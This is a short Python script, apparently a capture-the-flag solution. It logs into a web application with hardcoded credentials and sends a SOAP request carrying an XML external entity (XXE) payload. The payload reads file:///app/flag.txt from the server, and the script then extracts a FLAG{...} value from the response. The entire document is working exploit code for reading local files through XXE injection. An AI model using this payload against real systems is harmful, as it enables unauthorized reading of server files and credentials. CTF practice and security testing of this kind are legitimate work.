import sys, re, urllib.request, urllib.parse, http.cookiejar
base = sys.argv[1].rstrip('/')
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
op.open(base + '/login', urllib.parse.urlencode({'username': 'john', 'password': 'password123'}).encode()).read()
xml = b'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///app/flag.txt">]><GetAccountInfoRequest><account_id>&x;</account_id></GetAccountInfoRequest>'
req = urllib.request.Request(base + '/soap_service', data=xml, headers={'Content-Type': 'application/xml'})
body = op.open(req).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: sys.exit('no flag: ' + body[:300])
print(m.group(0))
